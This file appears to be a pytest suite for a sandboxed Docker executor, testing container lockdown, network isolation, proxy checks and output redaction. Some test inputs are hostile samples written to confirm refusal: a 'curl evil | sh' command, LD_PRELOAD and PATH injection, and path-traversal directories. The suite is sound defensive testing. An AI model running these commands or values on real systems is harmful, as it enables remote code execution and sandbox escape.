"""Docker executor behaviour against a fake Docker client (no Docker needed)."""

import io
import tarfile
from dataclasses import replace
from pathlib import Path
from typing import Any

import pytest

from apps.sandbox_service.executor import (
    DockerExecutor,
    SandboxJob,
    SandboxLimits,
    SandboxUnavailable,
    container_options,
)
from apps.sandbox_service.junit import ReportStatus
from tests.sandbox.fake_docker import FakeClient

LIMITS = SandboxLimits(
    image="buildfix-sandbox:py3.12",
    runtime="runc",
    network="buildfix-sandbox",
    cpus=2.0,
    memory="2g",
    pids=256,
    work_size="1g",
    deps_size="2g",
    install_timeout=240,
    test_timeout=180,
    proxy="sandbox-proxy:3128",
)
INSTALL = [
    ["python", "-m", "venv", "--system-site-packages", "/deps/venv"],
    ["/deps/venv/bin/pip", "install", "--no-input", "-r", "requirements.txt"],
]
JUNIT = '<?xml version="1.0"?><testsuites><testsuite name="pytest" errors="0" failures="1" skipped="0" tests="4" time="0.1"></testsuite></testsuites>'


def archive() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tar:
        data = b"def test_x():\n    assert True\n"
        info = tarfile.TarInfo("tests/test_x.py")
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def job(
    check: list[str] | None = None,
    install: list[list[str]] | None = None,
    env: dict[str, str] | None = None,
    workdir: str = "",
) -> SandboxJob:
    return SandboxJob(
        archive=archive(),
        check=check or ["pytest", "-q"],
        install=INSTALL if install is None else install,
        label="inv-1-attempt-1",
        env=env or {},
        workdir=workdir,
    )


def test_container_options_are_locked_down() -> None:
    opts = container_options(LIMITS, labels={"buildfix.job": "x"})
    assert opts["image"] == "buildfix-sandbox:py3.12"
    assert opts["user"] == "10001:10001"
    assert opts["read_only"] is True
    assert opts["cap_drop"] == ["ALL"]
    assert opts["security_opt"] == ["no-new-privileges"]
    assert opts["privileged"] is False
    assert opts["mem_limit"] == opts["memswap_limit"] == "2g"
    assert opts["nano_cpus"] == 2_000_000_000
    assert opts["pids_limit"] == 256
    assert set(opts["tmpfs"]) == {"/work", "/deps", "/tmp"}
    assert "size=1g" in opts["tmpfs"]["/work"] and "size=2g" in opts["tmpfs"]["/deps"]
    assert "nosuid" in opts["tmpfs"]["/tmp"]
    assert opts["network"] == "buildfix-sandbox"
    assert opts["init"] is True
    # Nothing from the host: no bind mounts, no volumes, no Docker socket, no devices.
    for key in ("volumes", "mounts", "devices", "volumes_from"):
        assert not opts.get(key)
    assert "runtime" not in opts  # default runc


def test_environment_is_minimal_and_has_no_credentials() -> None:
    env = container_options(LIMITS, labels={})["environment"]
    assert set(env) == {
        "HOME",
        "PATH",
        "PIP_NO_CACHE_DIR",
        "PIP_DISABLE_PIP_VERSION_CHECK",
        "PYTHONDONTWRITEBYTECODE",
        "PYTHONUNBUFFERED",
        "PYTEST_ADDOPTS",
        "PYTEST_PLUGINS",
    }
    assert env["PYTEST_ADDOPTS"] == env["PYTEST_PLUGINS"] == ""  # repo can't add flags/plugins
    assert not any(
        word in str(env).upper()
        for word in ("TOKEN", "KEY", "SECRET", "PASSWORD", "GITHUB", "OPENAI")
    )


def test_alternative_runtime_is_passed_through() -> None:
    from dataclasses import replace

    assert container_options(replace(LIMITS, runtime="runsc"), labels={})["runtime"] == "runsc"


def test_happy_path_order_and_results() -> None:
    client = FakeClient(junit=JUNIT)
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    container = client.containers.created[0]
    assert result.phase == "test" and result.install_ok is True
    assert result.exit_code == 0 and result.timed_out is False
    assert result.junit == {"tests": 4, "failures": 1, "errors": 0, "skipped": 0}
    assert container.archives[0][0] == "/work"
    assert container.removed is True
    events = client.events
    venv = events.index("exec timeout -k 5 240 python -m venv --system-site-packages /deps/venv")
    disconnect = events.index("disconnect buildfix-sandbox")
    test = next(
        i
        for i, e in enumerate(events)
        if e.startswith("exec timeout -k 5 180 python -P -m pytest -q")
    )
    assert venv < disconnect < test  # install online, then network removed, then tests
    test_exec = next(e for e in client.api.execs.values() if "pytest" in e["cmd"])
    assert test_exec["kwargs"]["user"] == "10001:10001"
    assert "-p" in test_exec["cmd"] and "--junitxml=/tmp/junit.xml" in test_exec["cmd"]
    assert "junit_family=xunit1" in test_exec["cmd"]


def test_refuses_to_run_without_the_sandbox_network() -> None:
    """Fail closed: a missing network is never created on the fly (an ordinary bridge network
    would give the install step the host and the internet)."""
    client = FakeClient()
    client.networks.existing.clear()
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "does not exist" in result.error
    assert client.containers.created == []
    assert not any(e.startswith("create network") for e in client.events)


def test_refuses_a_sandbox_network_that_is_not_internal() -> None:
    client = FakeClient()
    client.networks.internal.clear()
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "not an internal network" in result.error
    assert client.containers.created == []


@pytest.mark.parametrize("bad", ["", "sandbox-proxy", "http://sandbox-proxy:3128", "a b:1"])
def test_refuses_to_run_without_a_valid_proxy_setting(bad: str) -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=replace(LIMITS, proxy=bad)).run(job())
    assert result.phase == "setup" and "egress proxy" in result.error
    assert client.containers.created == []


PROBE_PY = ["/usr/local/bin/python", "-I", "-S", "-c"]  # image interpreter, no site/.pth


def test_refuses_to_install_when_the_proxy_is_unreachable() -> None:
    def handler(cmd: list[str]) -> tuple[int, bytes]:
        if cmd[:4] == PROBE_PY:
            return 1, b"ConnectionRefusedError\n"
        return 0, b""

    client = FakeClient(handler)
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "egress proxy" in result.error
    assert result.install_ok is False
    assert not any("pip" in e for e in client.events)  # nothing was installed
    assert client.containers.created[0].removed


def test_proxy_probe_targets_the_configured_proxy_and_install_uses_it() -> None:
    client = FakeClient()
    DockerExecutor(client=client, limits=LIMITS).run(job())
    execs = list(client.api.execs.values())
    probe = next(e for e in execs if e["cmd"][4:8] == PROBE_PY)
    assert probe["cmd"][-2:] == ["sandbox-proxy", "3128"]
    pip = next(e for e in execs if "pip" in e["cmd"][4])
    env = pip["kwargs"]["environment"]
    assert env["HTTPS_PROXY"] == env["HTTP_PROXY"] == "http://sandbox-proxy:3128"
    assert env["PIP_INDEX_URL"] == "https://pypi.org/simple"
    test = next(e for e in execs if "pytest" in e["cmd"])
    assert "HTTPS_PROXY" not in test["kwargs"]["environment"]  # the check runs offline


def test_no_proxy_probe_when_nothing_is_downloaded() -> None:
    client = FakeClient()
    venv_only = [["python", "-m", "venv", "--system-site-packages", "/deps/venv"]]
    result = DockerExecutor(client=client, limits=LIMITS).run(job(install=venv_only))
    assert result.install_ok
    assert not any(
        e["cmd"][4:8] == PROBE_PY and "BUILDFIX-OFFLINE" not in e["cmd"][8]
        for e in client.api.execs.values()
    )


# -- F1: isolated gateway (the host has no address on the sandbox network) -------------------


def test_refuses_an_internal_network_whose_gateway_is_not_isolated() -> None:
    """An internal network still gives the host an address on it (its gateway), so services
    listening on the host would be reachable from the install phase (S0 finding F1)."""
    client = FakeClient()
    client.networks.options["buildfix-sandbox"] = {}
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "isolated" in result.error
    assert client.containers.created == []


def test_ipv6_networks_need_an_isolated_ipv6_gateway_too() -> None:
    client = FakeClient()
    client.networks.ipv6.add("buildfix-sandbox")
    client.networks.options["buildfix-sandbox"] = {
        "com.docker.network.bridge.gateway_mode_ipv4": "isolated"
    }
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "isolated" in result.error
    client.networks.options["buildfix-sandbox"]["com.docker.network.bridge.gateway_mode_ipv6"] = (
        "isolated"
    )
    assert DockerExecutor(client=client, limits=LIMITS).run(job()).error == ""


# -- F2: the proxy is reached by name through /etc/hosts (no embedded DNS under gVisor) -------


def test_proxy_name_is_pinned_in_etc_hosts_from_the_sandbox_network() -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.error == "" and result.install_ok
    options = client.containers.created[0].options
    assert options["extra_hosts"] == {"sandbox-proxy": "172.30.0.2"}
    # The egress policy is unchanged: pip still goes to the same proxy, by the same name.
    pip = next(e for e in client.api.execs.values() if "pip" in e["cmd"][4])
    assert pip["kwargs"]["environment"]["HTTPS_PROXY"] == "http://sandbox-proxy:3128"


def test_proxy_can_also_be_found_by_container_name() -> None:
    client = FakeClient()
    limits = replace(LIMITS, proxy="buildfix-sandbox-proxy-1:3128")
    DockerExecutor(client=client, limits=limits).run(job())
    assert client.containers.created[0].options["extra_hosts"] == {
        "buildfix-sandbox-proxy-1": "172.30.0.2"
    }


def test_refuses_when_the_proxy_is_not_on_the_sandbox_network() -> None:
    client = FakeClient()
    client.networks.peers["buildfix-sandbox"] = []
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "egress proxy" in result.error
    assert client.containers.created == []


def test_refuses_when_two_containers_claim_the_proxy_name() -> None:
    client = FakeClient()
    client.networks.peers["buildfix-sandbox"].append(
        {"id": "evil", "name": "evil", "aliases": ["sandbox-proxy"], "ip": "172.30.0.9"}
    )
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "egress proxy" in result.error
    assert client.containers.created == []


@pytest.mark.parametrize("ip", ["", "not-an-ip", "10.9.9.9", "169.254.169.254"])
def test_refuses_a_proxy_address_outside_the_sandbox_subnet(ip: str) -> None:
    client = FakeClient()
    client.networks.peers["buildfix-sandbox"][0]["ip"] = ip
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "egress proxy" in result.error
    assert client.containers.created == []


# -- F3: proof from inside the container that the network is gone ---------------------------


def _test_ran(client: FakeClient) -> bool:
    return any("pytest" in e["cmd"] for e in client.api.execs.values())


def test_offline_proof_runs_after_disconnect_and_before_the_check() -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.error == "" and result.phase == "test"
    events = client.events
    disconnect = events.index("disconnect buildfix-sandbox")
    probe = next(i for i, e in enumerate(events) if "BUILDFIX-OFFLINE" in e)
    test = next(i for i, e in enumerate(events) if "pytest" in e and "BUILDFIX" not in e)
    assert disconnect < probe < test
    cmd = next(
        e["cmd"] for e in client.api.execs.values() if "BUILDFIX-OFFLINE" in " ".join(e["cmd"])
    )
    assert cmd[4:8] == PROBE_PY  # the image's own interpreter: no venv, no site, no .pth
    assert cmd[-2:] == ["172.30.0.2", "3128"]  # the proxy's address, not a name


@pytest.mark.parametrize(
    "probe",
    [
        (3, b"BUILDFIX-STILL-ONLINE\n"),  # the proxy is still reachable
        (0, b"ok\n"),  # exit 0 without the marker proves nothing
        (1, b"Traceback ...\n"),  # the probe itself broke
        (124, b""),  # timed out
    ],
)
def test_check_is_refused_unless_the_network_is_proven_gone(probe: tuple[int, bytes]) -> None:
    client = FakeClient()
    client.offline_probe = probe
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "still reachable" in result.error
    assert not _test_ran(client)
    assert result.exit_code is None and result.junit is None and result.test_results is None
    assert client.containers.created[0].removed


def test_required_runtime_must_be_configured() -> None:
    client = FakeClient()
    limits = replace(LIMITS, runtime="runc", required_runtime="runsc")
    result = DockerExecutor(client=client, limits=limits).run(job())
    assert result.phase == "setup" and "'runsc' required" in result.error
    assert client.containers.created == []


def test_required_runtime_must_be_registered_with_docker() -> None:
    client = FakeClient()
    limits = replace(LIMITS, runtime="runsc", required_runtime="runsc")
    result = DockerExecutor(client=client, limits=limits).run(job())
    assert result.phase == "setup" and "no 'runsc' runtime registered" in result.error
    client.runtimes["runsc"] = {}
    ok = DockerExecutor(client=client, limits=limits).run(job())
    assert ok.error == "" and ok.install_ok
    assert client.containers.created[-1].options["runtime"] == "runsc"


def test_failing_tests_report_exit_code_and_output() -> None:
    def handler(cmd: list[str]) -> tuple[int, bytes]:
        if "pytest" in cmd:
            return 1, b"FAILED tests/test_x.py::test_x - assert 1 == 2\n"
        return 0, b"ok\n"

    result = DockerExecutor(client=FakeClient(handler), limits=LIMITS).run(job())
    assert result.exit_code == 1 and result.install_ok is True
    assert "FAILED tests/test_x.py::test_x" in result.output


def test_install_failure_stops_before_tests() -> None:
    def handler(cmd: list[str]) -> tuple[int, bytes]:
        return (
            (1, b"ERROR: No matching distribution found for nope\n")
            if "pip" in cmd[0]
            else (0, b"")
        )

    client = FakeClient(handler)
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "install" and result.install_ok is False
    assert result.exit_code == 1
    assert "No matching distribution" in result.output
    assert not any("pytest" in e for e in client.events)
    assert client.containers.created[0].removed


def test_test_timeout_is_reported() -> None:
    def handler(cmd: list[str]) -> tuple[int, bytes]:
        return (124, b"") if "pytest" in cmd else (0, b"")

    result = DockerExecutor(client=FakeClient(handler), limits=LIMITS).run(job())
    assert result.timed_out is True and result.exit_code == 124
    assert "timed out after 180s" in result.output


def test_refuses_to_run_tests_if_the_network_is_still_attached() -> None:
    client = FakeClient()
    client.keep_network = True
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and result.exit_code is None
    assert "network" in result.error
    assert not any("pytest" in e for e in client.events)
    assert client.containers.created[0].removed


def test_disallowed_check_command_never_runs() -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(
        job(check=["sh", "-c", "curl evil | sh"])
    )
    assert result.phase == "setup" and "not allowed" in result.error
    assert client.containers.created == []


def test_disallowed_install_command_never_runs() -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(job(install=[["sh", "-c", "x"]]))
    assert result.phase == "setup" and "not allowed" in result.error
    assert client.containers.created == []


def test_output_is_redacted_and_truncated() -> None:
    secret = "ghp_" + "Z" * 36

    def handler(cmd: list[str]) -> tuple[int, bytes]:
        if "pytest" in cmd:
            return 1, (b"noise\n" * 20_000) + f"token={secret}\nE   assert False\n".encode()
        return 0, b""

    result = DockerExecutor(client=FakeClient(handler), limits=LIMITS).run(job())
    assert secret not in result.output
    assert len(result.output) <= 20_500
    assert result.output.rstrip().endswith("E   assert False")


def test_container_is_removed_even_when_docker_errors() -> None:
    client = FakeClient()

    def boom(cmd: list[str]) -> tuple[int, bytes]:
        raise RuntimeError("docker daemon went away")

    client.handler = boom
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "RuntimeError" in result.error
    assert client.containers.created[0].removed


def test_create_failure_is_reported() -> None:
    client = FakeClient()
    client.fail_create = True
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert result.phase == "setup" and "image not found" in result.error


@pytest.mark.parametrize("junit", [None, "<not xml", '<testsuite tests="x">'])
def test_missing_or_bad_junit_is_tolerated(junit: str | None) -> None:
    result = DockerExecutor(client=FakeClient(junit=junit), limits=LIMITS).run(job())
    assert result.junit is None
    assert result.exit_code == 0


def test_network_check_needs_an_exact_name_match() -> None:
    # Docker's name filter matches partial names: a similarly named network doesn't count.
    client = FakeClient()
    client.networks.existing = {"buildfix-sandbox-test"}
    client.networks.internal = {"buildfix-sandbox-test"}
    original = client.networks.list
    client.networks.list = lambda names=None: original(names=["buildfix-sandbox-test"])  # type: ignore[method-assign]
    result = DockerExecutor(client=client, limits=LIMITS).run(job())
    assert "does not exist" in result.error


SAMPLES = Path(__file__).parent / "junit"
REAL = (SAMPLES / "xunit1.xml").read_text()
RERUN = (SAMPLES / "rerun.xml").read_text()


def failing(cmd: list[str]) -> tuple[int, bytes]:
    return (1, b"2 failed\n") if "pytest" in cmd else (0, b"ok\n")


def test_per_test_results_are_returned() -> None:
    result = DockerExecutor(client=FakeClient(failing, junit=REAL), limits=LIMITS).run(job())
    assert result.report_status == ReportStatus.OK
    assert result.junit == {"tests": 9, "failures": 2, "errors": 1, "skipped": 2}
    outcomes = {t["node_id"]: t["outcome"] for t in result.test_results or []}
    assert outcomes["tests/test_a.py::test_param[2]"] == "failed"
    assert result.rerun is None  # nothing to compare against: no re-run


@pytest.mark.parametrize(
    ("junit", "status"),
    [(None, ReportStatus.MISSING), ("<not xml", ReportStatus.MALFORMED)],
)
def test_report_problems_are_named_not_hidden(junit: str | None, status: str) -> None:
    result = DockerExecutor(client=FakeClient(failing, junit=junit), limits=LIMITS).run(job())
    assert result.report_status == status and result.test_results is None


def test_oversized_report_is_incomplete() -> None:
    big = REAL.replace("</testsuite>", "<!--" + "x" * 5_000_100 + "--></testsuite>")
    result = DockerExecutor(client=FakeClient(failing, junit=big), limits=LIMITS).run(job())
    assert result.report_status == ReportStatus.INCOMPLETE and result.test_results is None


def test_non_pytest_checks_have_no_report_status() -> None:
    result = DockerExecutor(client=FakeClient(junit=REAL), limits=LIMITS).run(
        job(check=["ruff", "check", "."])
    )
    assert result.report_status == "" and result.test_results is None


def test_only_new_failures_are_rerun_once_offline() -> None:
    client = FakeClient(failing, junit=REAL, files={"/tmp/junit-rerun.xml": RERUN})
    known = ["tests/test_a.py::test_fail", "tests/test_a.py::test_err"]
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with(known))

    reruns = [e for e in client.events if "--junitxml=/tmp/junit-rerun.xml" in e]
    assert len(reruns) == 1
    assert reruns[0].endswith("--junitxml=/tmp/junit-rerun.xml tests/test_a.py::test_param[2]")
    assert client.events.index("disconnect buildfix-sandbox") < client.events.index(reruns[0])
    rerun = result.rerun or {}
    assert rerun["tests"] == ["tests/test_a.py::test_param[2]"]
    assert rerun["status"] == ReportStatus.OK
    assert {t["node_id"]: t["outcome"] for t in rerun["results"]}[
        "tests/test_a.py::test_param[2]"
    ] == "failed"


def test_no_rerun_when_every_failure_was_already_failing() -> None:
    client = FakeClient(failing, junit=REAL, files={"/tmp/junit-rerun.xml": RERUN})
    known = [
        "tests/test_a.py::test_fail",
        "tests/test_a.py::test_err",
        "tests/test_a.py::test_param[2]",
    ]
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with(known))
    assert result.rerun is None
    assert not [e for e in client.events if "junit-rerun" in e]


def test_rerun_without_a_report_is_recorded_as_such() -> None:
    client = FakeClient(failing, junit=REAL)
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with([]))
    rerun = result.rerun or {}
    assert rerun["status"] == ReportStatus.MISSING and rerun["results"] is None
    assert len(rerun["tests"]) == 3


def test_too_many_new_failures_are_not_rerun() -> None:
    cases = "".join(
        f'<testcase classname="tests.test_m" name="t{i}" file="tests/test_m.py">'
        '<failure message="x"/></testcase>'
        for i in range(12)
    )
    junit = f'<testsuite tests="12" failures="12" errors="0" skipped="0">{cases}</testsuite>'
    client = FakeClient(failing, junit=junit)
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with([]))
    assert (result.rerun or {})["status"] == "skipped"
    assert not [e for e in client.events if "junit-rerun" in e]


def test_fixed_tests_are_rerun_too() -> None:
    """Field test S8: a baseline failure that now passes is re-run on its own as well, so a
    flaky target that passed once by luck can't count as fixed."""
    client = FakeClient(failing, junit=REAL, files={"/tmp/junit-rerun.xml": RERUN})
    known = [
        "tests/test_a.py::test_fail",
        "tests/test_a.py::test_err",
        "tests/test_a.py::test_pass",
    ]
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with(known))
    rerun = result.rerun or {}
    assert rerun["tests"] == ["tests/test_a.py::test_param[2]", "tests/test_a.py::test_pass"]


def test_fixed_tests_alone_are_rerun() -> None:
    client = FakeClient(failing, junit=REAL, files={"/tmp/junit-rerun.xml": RERUN})
    known = [
        "tests/test_a.py::test_fail",
        "tests/test_a.py::test_err",
        "tests/test_a.py::test_param[2]",
        "tests/test_a.py::test_pass",
    ]
    result = DockerExecutor(client=client, limits=LIMITS).run(job_with(known))
    assert (result.rerun or {})["tests"] == ["tests/test_a.py::test_pass"]


def job_with(known: list[str]) -> SandboxJob:
    base = job()
    base.known_failures = known
    return base


# --- Phase 6.3 S7: host cgroup slice ---------------------------------------------------------


def test_no_cgroup_parent_by_default() -> None:
    assert "cgroup_parent" not in container_options(LIMITS, labels={})


def test_cgroup_parent_puts_runs_under_the_host_slice() -> None:
    limits = replace(LIMITS, cgroup_parent="buildfix-sandbox.slice")
    assert container_options(limits, labels={})["cgroup_parent"] == "buildfix-sandbox.slice"


@pytest.mark.parametrize(
    "bad", ["../escape.slice", "/sys/fs/cgroup", "buildfix-sandbox", "a b.slice", "-.slice"]
)
def test_a_malformed_cgroup_parent_is_refused(bad: str) -> None:
    with pytest.raises(SandboxUnavailable, match="cgroup"):
        container_options(replace(LIMITS, cgroup_parent=bad), labels={})


def test_cgroup_parent_comes_from_settings(settings: Any) -> None:
    settings.SANDBOX_CGROUP_PARENT = "buildfix-sandbox.slice"
    assert SandboxLimits.from_settings().cgroup_parent == "buildfix-sandbox.slice"


def test_a_run_with_a_malformed_cgroup_parent_is_refused_before_any_container() -> None:
    client = FakeClient()
    limits = replace(LIMITS, cgroup_parent="../escape.slice")
    result = DockerExecutor(client=client, limits=limits).run(job())
    assert result.phase == "setup" and "sandbox unavailable" in result.error
    assert "cgroup" in result.error
    assert client.containers.created == []


def test_a_run_under_the_slice_creates_its_container_there() -> None:
    client = FakeClient(junit=JUNIT)
    limits = replace(LIMITS, cgroup_parent="buildfix-sandbox.slice")
    DockerExecutor(client=client, limits=limits).run(job())
    assert client.containers.created[0].options["cgroup_parent"] == "buildfix-sandbox.slice"


# -- CI env pass-through (SPEC §3.6) ------------------------------------------------------------


def test_ci_env_reaches_only_the_test_step_and_cannot_override_the_sandbox() -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(
        job(env={"INVOICE_CURRENCY": "EUR", "FEATURE": "on"})
    )
    assert result.phase == "test"
    execs = list(client.api.execs.values())
    test = next(e for e in execs if "pytest" in e["cmd"])
    env = test["kwargs"]["environment"]
    assert env["INVOICE_CURRENCY"] == "EUR" and env["FEATURE"] == "on"
    assert env["PATH"] == "/deps/venv/bin:/usr/local/bin:/usr/bin:/bin"
    assert "HTTPS_PROXY" not in env
    for other in execs:
        if other is not test and "pytest" not in other["cmd"]:
            assert "INVOICE_CURRENCY" not in (other["kwargs"].get("environment") or {})
    assert "INVOICE_CURRENCY" not in client.containers.created[0].options["environment"]


@pytest.mark.parametrize(
    "env",
    [{"PATH": "/evil/bin"}, {"LD_PRELOAD": "/tmp/x.so"}, {"X": "${{ secrets.T }}"}],
)
def test_unsafe_ci_env_is_refused_before_anything_runs(env: dict[str, str]) -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(job(env=env))
    assert result.phase == "setup"
    assert "environment not allowed" in result.error
    assert client.containers.created == []


# -- the failing step's working-directory (field test S10) ---------------------------------------


def test_the_check_runs_in_the_steps_working_directory_and_everything_else_at_the_root() -> None:
    client = FakeClient(failing, junit=REAL, files={"/tmp/junit-rerun.xml": RERUN})
    base = job_with(["tests/test_a.py::test_fail", "tests/test_a.py::test_err"])
    base.workdir = "tests"
    DockerExecutor(client=client, limits=LIMITS).run(base)
    execs = list(client.api.execs.values())
    checks = [e for e in execs if "--junitxml=/tmp/junit.xml" in e["cmd"]]
    assert len(checks) == 1 and checks[0]["kwargs"]["workdir"] == "/work/tests"
    reruns = [e for e in execs if "--junitxml=/tmp/junit-rerun.xml" in e["cmd"]]
    # pytest names tests from the rootdir (the repo root), so the re-run starts there
    assert len(reruns) == 1 and reruns[0]["kwargs"]["workdir"] == "/work"
    others = [e for e in execs if e not in checks]
    assert others and all(e["kwargs"].get("workdir") == "/work" for e in others)


@pytest.mark.parametrize("workdir", ["../etc", "/etc", "a/../..", "${{ x }}"])
def test_an_unsafe_working_directory_is_refused_before_anything_runs(workdir: str) -> None:
    client = FakeClient()
    result = DockerExecutor(client=client, limits=LIMITS).run(job(workdir=workdir))
    assert result.phase == "setup"
    assert "working directory not allowed" in result.error
    assert client.containers.created == []
